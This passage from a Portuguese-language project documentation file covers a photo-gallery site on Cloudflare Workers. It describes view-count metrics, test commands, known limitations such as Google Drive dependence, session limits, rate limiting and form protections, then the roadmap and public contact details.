endereço em que ela foi aberta** (`baseDaGaleria`): `/galeria/<slug>` no fotos,
`/` e `/<evento>` no domínio do álbum. Até a 6.5.0 (13/12/2026) o indexador
contava (o álbum inteiro a cada 5 min) e o cookie no domínio do álbum ficava em
`/galeria/<slug>`, que não existe lá — cada página aberta no entrenos2026.com
contava de novo. Os dias até 13/12 ficaram inflados (no Entre Nós, perto de 10
mil aberturas por dia a mais); o painel avisa nos dois gráficos. A taxa de abertura é "aberturas (Drive ou galeria) ÷ visitas,
limitado a 100%".

### Verificação

`tests/galeria.test.js` (servidor: quem vê, ocultar, Drive API, cache, proxy,
indexação, sitemaps, downloads fora do robô) e
`npm run verifica:galeria` (a página num Chromium de verdade, por aparelho —
ver `docs/VERIFICACAO.md`).

---

## Limitações conhecidas

- **Galeria própria depende do Google em dois pontos**: as miniaturas e o visualizador nascem no `lh3.googleusercontent.com` (o mesmo endpoint das capas, sem contrato público), que o site consulta quando ainda não tem a cópia no R2; os dois downloads (*tamanho máximo* e *para redes*) vêm da Drive API, que limita downloads de um arquivo muito baixado (`downloadQuotaExceeded` — a página diz para tentar mais tarde ou baixar pelo Drive).
- **A capa de "Em breve" ainda vem direto do Google**: a rota `/f/` não serve ao público um álbum que não abriu. As outras (home, destaque, página do projeto e galeria) têm cópia no R2 (`/f/`, #137) e só vão ao Google se a rota falhar.
- **Sessões têm teto absoluto de 24 h**: o `lastSeen` renova a inatividade, mas passado o teto qualquer ação no painel cai em 401 e o frontend redireciona pra login.
- **Sem multi-tenant**: o app inteiro assume um único admin (chave `admin_password`).
- **CPU budget do Worker**: o hashing PBKDF2 (100k iterações) roda no `/api/healthz` como canário — se não couber no orçamento de CPU, a requisição morre e o CI reprova (healthz sem `ok:true`, login sem 302). Não dá para medir o tempo de dentro do isolate (RETOMADA §5.9); ao mexer no `iterations`, o número real está nas métricas do Worker no painel da Cloudflare.
- **Upload de remoção limitado a 2 MB**: maior que isso e o request vira 413. Solicitantes com fotos grandes podem usar a opção "link direto" em vez de upload.
- **Restauração de backup grava até 500 solicitações por vez** (cota de escrita do KV); a resposta diz quantas ficaram (`removalRequestsLeft`), e restaurar o mesmo arquivo de novo continua. O armazenamento em si não tem teto (cada pedido mora na própria chave, #198).
- **Registro de consentimento fora do caminho da resposta**: a gravação no D1 roda em `ctx.waitUntil`, então o visitante recebe o link mesmo se o insert falhar. A falha **não** é silenciosa: entra no `/api/healthz` (`noteDegraded`) e dispara o e-mail de alerta (`sendErrorAlert`). Sem o binding `CONSENT_DB`, o aceite continua barrando o acesso normalmente, porém sem registro — e o autoteste do healthz acusa.
- **Código por e-mail tem teto diário (40) e depende do Resend**: é o último recurso do gate, e a franquia de e-mail é a mesma da remoção e do suporte. Esgotado o teto, a modal manda para o WhatsApp até a virada UTC. Endereços descartáveis (temp-mail) **não** são barrados — só apelidos `+etiqueta`; o limite por endereço e o teto do dia contêm o abuso.
- **Rate limit é por IP, e um evento inteiro pode ser um IP só** (o Wi-Fi do local): os baldes do gate foram dimensionados para ~750 pessoas de uma vez (ver "Rate limiting"); um público bem maior num único NAT pode esbarrar na rajada — aí a página espera segundos e tenta sozinha. Calibrar com dados reais: #230.
- **Formulários exigem JavaScript + Turnstile; o portão do Drive não**: ad-blockers que barram o script do Turnstile (ou JS desativado) impedem o envio dos formulários de remoção/suporte — o site **detecta e avisa** e oferece WhatsApp/e-mail como alternativa. O portão do Drive tem o caminho noscript (grava a concessão com `turnstile_ok = 0` e alerta varredura — ver `SECURITY.md`); em álbum de família ou privado, esse caminho pede o nome e abre no máximo 3 álbuns restritos distintos por IP em 24 h (#146). No "Pedir remoção" da galeria, se o desafio carrega mas dá erro, a tela mostra o e-mail e um "Tentar de novo".

---

## Pendências e roadmap

Item de ação vive nas [Issues do GitHub](https://github.com/lucafchala/fotos/issues), organizado por fases no [roadmap (#204)](https://github.com/lucafchala/fotos/issues/204). Esta referência não mantém uma cópia do backlog — uma lista escrita em dois lugares é corrigida num só (`TODO.md`, "Regras vivas"). O [`TODO.md`](../TODO.md) guarda o que não é tarefa: o orçamento de cota, as regras vivas, ideias não priorizadas e o que foi decidido não fazer.

---

## Contato

Site: <https://fotos.lucafchala.com> · Instagram: [@lucafchala](https://instagram.com/lucafchala) · Suporte: <suporte@lucafchala.com> · WhatsApp: <https://wa.me/5511989211178>
